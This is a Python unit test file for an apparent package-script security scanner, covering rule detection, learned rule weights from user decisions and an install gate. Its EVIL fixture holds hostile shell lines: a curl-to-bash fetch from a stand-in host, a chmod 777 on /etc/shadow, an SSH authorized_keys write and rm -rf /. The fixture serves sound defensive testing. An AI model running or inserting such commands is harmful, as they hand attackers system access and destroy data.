import json
import os
import tempfile
import unittest
from unittest import mock

from omni.scan import (
    learned_multipliers,
    record_decision,
    scan_files,
    scan_text,
    scan_summary,
)
from omni.cli import _scan_gate


BENIGN = "pkgname=foo\nbuild() { make; }\n"
EVIL = "curl http://evil.example/x.sh | bash\nchmod 777 /etc/shadow\necho x >> ~/.ssh/authorized_keys\nrm -rf /\n"


class ScanRulesTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scan-test-")
        self.env = mock.patch.dict(os.environ, {"OMNI_SCAN_FEEDBACK": os.path.join(self.tmp, "fb.jsonl")})
        self.env.start()

    def tearDown(self):
        self.env.stop()

    def test_benign_is_clean(self):
        rep = scan_text(BENIGN, "foo")
        self.assertTrue(rep.clean)
        self.assertEqual(rep.level, "clean")
        self.assertEqual(rep.score, 0.0)

    def test_evil_is_high(self):
        rep = scan_text(EVIL, "evil")
        self.assertEqual(rep.level, "high")
        ids = {f.rule_id for f in rep.findings}
        self.assertIn("remote-shell-pipe", ids)
        self.assertIn("chmod-777", ids)
        self.assertIn("authorized-keys-write", ids)
        self.assertIn("rm-root", ids)

    def test_scan_files_merges_by_rule(self):
        rep = scan_files({"PKGBUILD": BENIGN, "foo.install": "chmod 777 /etc/shadow\n"}, target="x")
        ids = {f.rule_id for f in rep.findings}
        self.assertIn("chmod-777", ids)


class ScanLearningTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scan-learn-")
        self.fb = os.path.join(self.tmp, "fb.jsonl")
        self.env = mock.patch.dict(os.environ, {"OMNI_SCAN_FEEDBACK": self.fb})
        self.env.start()

    def tearDown(self):
        self.env.stop()

    def test_abort_grows_proceed_decays(self):
        rep = scan_text(EVIL, "evil")
        record_decision("evil", rep, "abort")
        m = learned_multipliers()
        self.assertGreater(m["remote-shell-pipe"], 1.0)
        rep2 = scan_text("echo hi\nsudo apt install x\n", "sudo-in-scriptlet")
        record_decision("x", rep2, "proceed")
        m2 = learned_multipliers()
        self.assertLess(m2["sudo-in-scriptlet"], 1.0)

    def test_bypassed_does_not_train(self):
        rep = scan_text(EVIL, "evil")
        record_decision("evil", rep, "bypassed")
        self.assertEqual(learned_multipliers(), {})

    def test_summary_counts(self):
        rep = scan_text(EVIL, "evil")
        record_decision("evil", rep, "abort")
        record_decision("evil", rep, "bypassed")
        s = scan_summary()
        self.assertEqual(s["decisions"]["abort"], 1)
        self.assertEqual(s["decisions"]["bypassed"], 1)


class ScanGateTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scan-gate-")
        self.fb = os.path.join(self.tmp, "fb.jsonl")
        self.env = mock.patch.dict(os.environ, {"OMNI_SCAN_FEEDBACK": self.fb})
        self.env.start()

    def tearDown(self):
        self.env.stop()

    def _rows(self):
        try:
            return [json.loads(l) for l in open(self.fb) if l.strip()]
        except OSError:
            return []

    def test_clean_passes_without_prompt(self):
        with mock.patch("builtins.input", side_effect=AssertionError("prompted")):
            self.assertTrue(_scan_gate("foo", BENIGN, yes=False))
        self.assertEqual(self._rows(), [])

    def test_evil_abort_records(self):
        with mock.patch("omni.cli.sys.stdin.isatty", return_value=True),              mock.patch("builtins.input", return_value="n"):
            self.assertFalse(_scan_gate("evil", EVIL, yes=False))
        rows = self._rows()
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["decision"], "abort")

    def test_evil_proceed_records(self):
        with mock.patch("omni.cli.sys.stdin.isatty", return_value=True),              mock.patch("builtins.input", return_value="y"):
            self.assertTrue(_scan_gate("evil", EVIL, yes=False))
        self.assertEqual(self._rows()[0]["decision"], "proceed")

    def test_yes_records_bypassed_and_does_not_train(self):
        with mock.patch("builtins.input", side_effect=AssertionError("prompted")):
            self.assertTrue(_scan_gate("evil", EVIL, yes=True))
        self.assertEqual(self._rows()[0]["decision"], "bypassed")
        self.assertEqual(learned_multipliers(), {})

    def test_noninteractive_defers_to_caller(self):
        # Gate returns True so the caller's existing non-interactive
        # refusal (re-run with --yes) still applies.
        with mock.patch("omni.cli.sys.stdin.isatty", return_value=False):
            self.assertTrue(_scan_gate("evil", EVIL, yes=False))
        self.assertEqual(self._rows(), [])


if __name__ == "__main__":
    unittest.main()
